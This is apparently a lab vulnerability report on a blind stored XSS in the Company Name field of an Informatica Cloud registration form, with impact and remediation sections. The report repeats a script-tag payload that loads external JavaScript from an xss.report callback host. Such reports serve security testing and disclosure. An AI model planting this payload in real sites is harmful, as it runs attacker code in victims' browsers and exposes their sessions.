## Blind Stored XSS - Informatica

## Description
The Informatica Cloud application is vulnerable to Stored Cross-Site Scripting (XSS) through the **Company Name** field in the account registration form. The application stores the supplied input and later renders it on the profile page without properly preventing JavaScript execution.

**Affected URL:** https://partners.pwnedbox.site/index.php?view=register  
**HTTP Method:** POST  
**Affected Parameter:** Company Name

## Steps to Reproduce
1. Navigate to the registration page.
2. Fill in the required account details.
3. Enter the following payload in the **Company Name** field:

   ```html
   '"><script src=https://xss.report/c/hakama6969></script>
   ```

4. Submit the registration form.
5. Open the resulting profile page and observe the behavior of the stored input.

## POC (Proof of Concept)
**Lab Address:** https://partners.pwnedbox.site  
**HTTP Method:** POST  
**Vulnerable Parameter:** Company Name

**Payload:**
```html
'"><script src=https://xss.report/c/hakama6969></script>
```

**Request Parameter:**
```http
Company Name='"><script src=https://xss.report/c/hakama6969></script>
```

**Observed Result:**

The application stores the supplied payload in the Company Name field. When the profile page renders the stored value, the injected external JavaScript is loaded and executed in the browser, demonstrating Stored XSS.

**Screenshot:**

<img width="1920" height="1200" alt="image" src="https://github.com/user-attachments/assets/eafb6f70-4888-4bd0-baa4-0aa7a9a7cf24" />

<img width="1920" height="1200" alt="image" src="https://github.com/user-attachments/assets/01dc9a1d-fdeb-41fd-bb32-cb9dd75eeeb0" />

<img width="1920" height="1200" alt="image" src="https://github.com/user-attachments/assets/06ec5bd2-758d-45e7-853c-f578017c559b" />

## Impact
An attacker could exploit this vulnerability by submitting a malicious script through the Company Name field. The payload may execute whenever a user or administrator views the affected profile, potentially enabling:

- JavaScript execution in the context of the application.
- Manipulation of displayed profile content.
- Phishing through injected or modified page elements.
- Unauthorized actions within the affected user's session, depending on the application's security controls.

## Remediation
1. Apply context-aware output encoding before rendering the Company Name value.
2. Treat registration fields as untrusted input and prevent unsafe HTML or script content from being stored or rendered.
3. Implement server-side validation and appropriate HTML sanitization.
4. Deploy a restrictive Content Security Policy (CSP) to reduce the risk of script execution.
